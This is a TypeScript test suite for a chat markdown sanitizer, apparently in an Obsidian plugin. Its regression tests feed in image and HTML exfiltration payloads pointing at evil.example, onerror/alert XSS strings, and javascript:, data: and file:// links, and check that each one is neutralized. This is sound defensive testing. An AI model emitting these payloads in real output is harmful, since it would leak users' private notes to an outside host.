import assert from 'node:assert/strict';
import { test } from 'node:test';
import { isLocalReference, isSafeLinkHref, isUnsafeAttribute, NEUTRALIZER, restoreNeutralized, sanitizeChatMarkdown } from '../src/core/markdownSafety';

/** What the user sees once the renderer removed the invisible neutralizers. */
const visible = (markdown: string): string => restoreNeutralized(sanitizeChatMarkdown(markdown));

/**
 * The security invariant, independent of how any parser reads the text: no
 * `<` that can open a tag, no `![` and no inline code whose first character
 * is visible to other plugins' post-processors.
 */
function assertInert(output: string): void {
  assert.ok(!/<[A-Za-z/!?]/.test(output), `tag opener left in ${JSON.stringify(output)}`);
  assert.ok(!output.includes('!['), `image or embed left in ${JSON.stringify(output)}`);
  for (const match of output.matchAll(/`+ ?/g)) {
    const after = output[match.index + match[0].length];
    if (after !== undefined && after !== '\n' && !/^(?:[ \t>]|(?:[-+*]|\d{1,9}[.)])[ \t])*$/.test(output.slice(output.lastIndexOf('\n', match.index) + 1, match.index))) {
      assert.equal(after, NEUTRALIZER, `inline code without neutralizer in ${JSON.stringify(output)}`);
    }
  }
}

test('turns remote images into plain links (no automatic fetch)', () => {
  const out = sanitizeChatMarkdown('Siehe ![x](https://evil.example/?q=geheim)');
  assertInert(out);
  assert.ok(out.includes('https://evil.example/?q=geheim'));
});

test('neutralizes raw HTML outside code', () => {
  const out = sanitizeChatMarkdown('Hallo <img src=x onerror=alert(1)> Welt');
  assertInert(out);
  assert.ok(visible('Hallo <img src=x> Welt').includes('<img src=x>'), 'the text stays readable');
});

test('turns embeds into links so unshared notes are not rendered', () => {
  const out = sanitizeChatMarkdown('Hier: ![[Geheime Notiz]]');
  assertInert(out);
  assert.ok(out.includes('[[Geheime Notiz]]'));
});

test('rewrites code block languages that trigger plugins', () => {
  const out = sanitizeChatMarkdown('```dataviewjs\ndv.pages()\n```');
  assert.ok(!out.includes('dataviewjs'), out);
  assert.ok(out.includes('dv.pages()'));
});

test('keeps allowed code blocks and HTML inside code visibly untouched', () => {
  const input = '```html\n<div>ok</div>\n```';
  assert.equal(visible(input), input);
  assertInert(sanitizeChatMarkdown(input));
});

test('closes an unterminated fence', () => {
  const out = sanitizeChatMarkdown('```js\nconst a = 1;');
  assert.equal(out.trim().split('\n').pop(), '```');
});

// Regression tests for the audit finding F1: patterns that got a remote image past the old line-based sanitizer.
const EVIL = 'https://evil.example/c?d=SECRET';
const BYPASSES: Record<string, string> = {
  'backslash-escaped backtick before HTML': `\\\`<img src="${EVIL}">\``,
  'inline code span over two lines': `a \`abc\ndef\` <img src="${EVIL}"> \`y\``,
  'image with a line break after "("': `![x](\n${EVIL}\n)`,
  'image alt text over two lines': `![multi\nline](${EVIL})`,
  'image alt text with nested brackets': `![a [b] c](${EVIL})`,
  'shortcut reference image': `![logo]\n\n[logo]: ${EVIL}`,
  'collapsed reference image': `![logo][]\n\n[logo]: ${EVIL}`,
  'tab-indented fake fence': `\t\`\`\`\n<img src="${EVIL}">\n\t\`\`\``,
  'reference definition over two lines': `![logo][r]\n\n[r]:\n${EVIL}`,
  'HTML in math': `$<img src="${EVIL}">$`,
  'HTML comment': `<!-- x --><img src="${EVIL}">`,
  'SVG image': `<svg><image href="${EVIL}"/></svg>`,
  'closing tag and processing instruction': `</p><?xml x?><iframe src="${EVIL}">`,
  'embed of a web address': `![[${EVIL}]]`,
};

for (const [name, payload] of Object.entries(BYPASSES)) {
  test(`F1 regression: ${name} cannot produce HTML or an image`, () => {
    assertInert(sanitizeChatMarkdown(payload));
  });
}

test('F1 regression: neutralizing does not depend on code detection (fuzzed combinations)', () => {
  const parts = ['`', '``', '\\`', '\n', '\t', '> ', '- ', '1. ', '```', '~~~', '$', '$$', '\\(', '<img src=x>', '![a](u)', '![[n]]', '<', '!', '[', ']', '(', ')', 'text', ' '];
  let seed = 7;
  const random = (): number => {
    seed = (seed * 1103515245 + 12345) % 2147483648;
    return seed / 2147483648;
  };
  for (let round = 0; round < 500; round++) {
    let input = '';
    for (let i = 0; i < 24; i++) {
      input += parts[Math.floor(random() * parts.length)];
    }
    assertInert(sanitizeChatMarkdown(input));
  }
});

test('F6 regression: inline code cannot run Dataview queries in the chat', () => {
  for (const input of ['Ergebnis: `$= dv.current().file.name`', 'x `` $=dv.x `` y', 'Name: `= this.file.name`']) {
    const out = sanitizeChatMarkdown(input);
    assertInert(out);
    assert.ok(!/`\s*\$?=/.test(out), out);
  }
});

test('F6 regression: plugin code blocks inside quotes and lists get a safe language', () => {
  for (const input of ['> ```dataviewjs\n> dv.paragraph(1)\n> ```', '- ```dataviewjs\n  dv.paragraph(1)\n  ```', '1. ~~~dataview\n   LIST\n   ~~~']) {
    const out = sanitizeChatMarkdown(input);
    assert.ok(!/dataview/.test(out.split('\n')[0]), out);
    assert.ok(out.includes('text'), out);
  }
});

test('comparison signs in code and indented code are shown as typed, not as entities', () => {
  assert.equal(visible('    if (a < b) {'), '    if (a < b) {');
  assert.equal(visible('`a <\nb`'), '`a <\nb`');
  assert.equal(visible('```ts\nconst a: Array<string> = [];\n```'), '```ts\nconst a: Array<string> = [];\n```');
});

test('F15 regression: only web, mail and in-page links stay clickable', () => {
  assert.ok(isSafeLinkHref('https://example.org/a'));
  assert.ok(isSafeLinkHref('http://example.org'));
  assert.ok(isSafeLinkHref('mailto:a@example.org'));
  assert.ok(isSafeLinkHref('#fn-1'));
  for (const href of ['obsidian://advanced-uri?vault=x&commandid=y', 'file:///C:/Windows/System32/calc.exe', 'javascript:alert(1)', 'data:text/html,x', ' JAVASCRIPT:alert(1)']) {
    assert.ok(!isSafeLinkHref(href), href);
  }
});

test('attributes that load resources or run code are recognized', () => {
  assert.ok(isUnsafeAttribute('onerror', 'x'));
  assert.ok(isUnsafeAttribute('SRC', 'https://evil'));
  assert.ok(isUnsafeAttribute('srcset', 'x 1x'));
  assert.ok(isUnsafeAttribute('style', 'background: url(https://evil/x.png)'));
  assert.ok(!isUnsafeAttribute('style', 'text-align: center'));
  assert.ok(!isUnsafeAttribute('class', 'internal-link'));
  assert.ok(!isUnsafeAttribute('href', 'https://example.org'));
  assert.ok(isUnsafeAttribute('xlink:href', 'https://evil/x.svg#a'), 'remote SVG reference');
  assert.ok(!isUnsafeAttribute('xlink:href', '#MJX-TEX-I-1D465'), 'glyph of a rendered formula');
});

test('SVG references inside the page are kept, all others removed', () => {
  assert.ok(isLocalReference('#MJX-1'));
  for (const value of ['https://evil/x.svg#a', '//evil/x', 'data:image/svg+xml,x', '# x', '']) {
    assert.ok(!isLocalReference(value), value);
  }
});
